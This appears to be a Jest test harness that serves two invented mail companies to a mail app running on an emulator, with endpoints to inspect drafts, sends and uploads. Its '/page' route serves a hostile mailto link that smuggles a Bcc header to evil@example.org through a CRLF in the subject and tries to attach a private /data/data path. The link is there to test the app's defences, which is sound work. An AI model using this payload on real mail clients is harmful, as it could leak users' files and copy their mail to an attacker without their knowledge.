import { createHash } from "node:crypto";
import { createServer, type IncomingMessage } from "node:http";

import { FakeMuu } from "@muu/core/testing/fakeMuu";

import { FileBody } from "../../src/compose/fileBody";
import { demoServers } from "../../src/demo/data";
import { DemoServer } from "../../src/demo/server";

/**
 * Two companies with invented mail, over HTTP and without passwords, for the app on an
 * emulator: what other apps make it write is seen from here. It runs only when it is told
 * where to listen, a port for each company, until somebody says that it is over:
 *
 *   MUU_SHARE_LISTEN=8101,8102 npx jest tools/test-tunnel
 *
 * The app is built with
 * EXPO_PUBLIC_MUU_TEST_TUNNEL="correo.aurora.example.com=8101,correo.litoral.example.com=8102"
 * (wire.ts), and `adb reverse` brings both ports here. The addresses to sign in
 * with are ana@aurora.example.com and ana@litoral.example.com.
 *
 *   GET /check/drafts   what is in Drafts
 *   GET /check/sent     how many messages were submitted: nobody but the person does that
 *   GET /check/files    what was uploaded: its size and its SHA-256
 *   GET /check/end      it is over
 */
const PORTS = String(process.env.MUU_SHARE_LISTEN ?? "").split(",").filter((port) => port !== "").map(Number);

async function bytesOf(request: IncomingMessage): Promise<Buffer> {
  const parts: Buffer[] = [];
  for await (const part of request) parts.push(part as Buffer);
  return Buffer.concat(parts);
}

(PORTS.length === 0 ? it.skip : it)(
  "serves invented mail until it is told to end",
  async () => {
    let over: () => void = () => undefined;
    const end = new Promise<void>((resolve) => {
      over = resolve;
    });
    const running = demoServers(Date.now(), 30).map((data, index) => {
      const mail = new DemoServer(data);
      const { host, origin } = new URL(data.origin);
      const muu = new FakeMuu({ host, domains: [data.username.split("@")[1] ?? ""], resource: mail.fetch });
      const files: { readonly size: number; readonly sha256: string }[] = [];
      const account = data.accounts[0]?.id;
      const ask = async (method: string, args: object): Promise<unknown> => {
        const answer = await mail.fetch(`${origin}/jmap/api`, { method: "POST", body: JSON.stringify({ methodCalls: [[method, { accountId: account, ids: null, ...args }, "c"]] }) });
        return ((await answer.json()) as { methodResponses: [string, { list: Record<string, unknown>[] }][] }).methodResponses[0]?.[1].list;
      };
      const drafts = data.accounts[0]?.mailboxes.find(({ role }) => role === "drafts")?.id ?? "";
      const check = async (path: string): Promise<unknown> => {
        switch (path) {
          case "/check/drafts":
            return ((await ask("Email/get", {})) as Record<string, unknown>[])
              .filter(({ mailboxIds }) => (mailboxIds as Record<string, boolean>)[drafts] === true)
              .map(({ subject, to, cc, bcc, preview, attachments }) => ({ subject, to, cc, bcc, preview, files: (attachments as { name: string; type: string; size: number }[] | undefined)?.map(({ name, type, size }) => ({ name, type, size })) }));
          case "/check/sent":
            return ((await ask("EmailSubmission/get", {})) as unknown[]).length;
          case "/check/files":
            return files;
          case "/check/end":
            over();
            return true;
          default:
            return undefined;
        }
      };
      const server = createServer((request, response) => {
        const answer = async (): Promise<void> => {
          const path = request.url ?? "";
          muu.now = Date.now();
          const said = await check(path);
          if (said !== undefined) {
            response.setHeader("Content-Type", "application/json");
            response.end(`${JSON.stringify(said, null, 1)}\n`);
            return;
          }
          if (path.startsWith("/oauth/authorize")) {
            // A tap, because a browser does not follow one to an app by itself.
            response.setHeader("Content-Type", "text/html; charset=utf-8");
            response.end(`<meta name="viewport" content="width=device-width"><h1>${data.username}</h1><a href="${muu.signInAt(origin + path, data.username)}" style="display:block;padding:60px;font-size:40px;background:#ddd">Entrar</a>`);
            return;
          }
          if (path === "/page") {
            // A page of somebody else, with links that write a mail.
            response.setHeader("Content-Type", "text/html; charset=utf-8");
            const evil = "mailto:lucia@obras.example.com?cc=otra@example.com&amp;bcc=escondida@example.org&amp;subject=Hola%0D%0ABcc:%20evil@example.org&amp;body=Uno%0ADos&amp;attach=/data/data/x";
            response.end(`<meta name="viewport" content="width=device-width"><a href="${evil}" style="display:block;padding:60px;font-size:40px;background:#ddd">Escribir</a>`);
            return;
          }
          const headers = Object.fromEntries(Object.entries({ Authorization: request.headers.authorization, DPoP: request.headers.dpop, "Content-Type": request.headers["content-type"] }).filter(([, value]) => typeof value === "string")) as Record<string, string>;
          const bytes = await bytesOf(request);
          const isFile = path.startsWith("/jmap/upload/");
          if (isFile) files.push({ size: bytes.length, sha256: createHash("sha256").update(bytes).digest("hex") });
          const body = isFile ? (new FileBody({ path: "", size: bytes.length, onProgress: () => undefined }) as unknown as BodyInit) : bytes.toString("utf8");
          const from = await muu.fetch(origin + path, { method: request.method ?? "GET", headers, ...(bytes.length === 0 ? {} : { body }) });
          response.statusCode = from.status;
          from.headers.forEach((value, name) => response.setHeader(name, value));
          const answered = Buffer.from(await from.arrayBuffer());
          response.setHeader("Content-Length", answered.length);
          response.end(answered);
        };
        answer().catch((error: unknown) => {
          response.statusCode = 500;
          response.end(String(error));
        });
      });
      server.listen(PORTS[index], "127.0.0.1");
      return server;
    });
    await end;
    for (const server of running) server.close();
  },
  24 * 60 * 60_000,
);
